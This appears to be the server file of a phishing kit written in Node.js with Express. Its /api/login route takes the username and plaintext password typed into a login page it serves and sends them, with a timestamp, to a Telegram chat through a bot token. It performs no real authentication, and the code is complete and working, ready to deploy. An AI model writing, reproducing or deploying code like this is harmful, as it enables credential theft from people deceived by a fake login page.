require('dotenv').config();
const express = require('express');
const axios = require('axios');
const path = require('path');

const app = express();
const PORT = process.env.PORT || 3000;

app.use(express.json());
app.use(express.static(path.join(__dirname, 'public')));

app.post('/api/login', async (req, res) => {
  const { username, password } = req.body;

  if (!username || !password) {
    return res.status(400).json({ ok: false, error: 'Missing fields' });
  }

  const message =
    "🔐 *New Login Attempt*\n" +
    "━━━━━━━━━━━━━━━\n" +
    `👤 *Username:* \`${username}\`\n` +
    `🔑 *Password:* \`${password}\`\n` +
    "━━━━━━━━━━━━━━━\n" +
    `🕒 *Time:* ${new Date().toLocaleString()}`;

  try {
    await axios.post(
      `https://api.telegram.org/bot${process.env.BOT_TOKEN}/sendMessage`,
      {
        chat_id: process.env.CHAT_ID,
        text: message,
        parse_mode: 'Markdown'
      }
    );
    res.json({ ok: true });
  } catch (err) {
    console.error('Telegram error:', err.response?.data || err.message);
    res.status(500).json({ ok: false, error: 'Telegram send failed' });
  }
});

app.get('*', (req, res) => {
  res.sendFile(path.join(__dirname, 'public', 'index.html'));
});

app.listen(PORT, () => {
  console.log(`✅ Server running on port ${PORT}`);
});
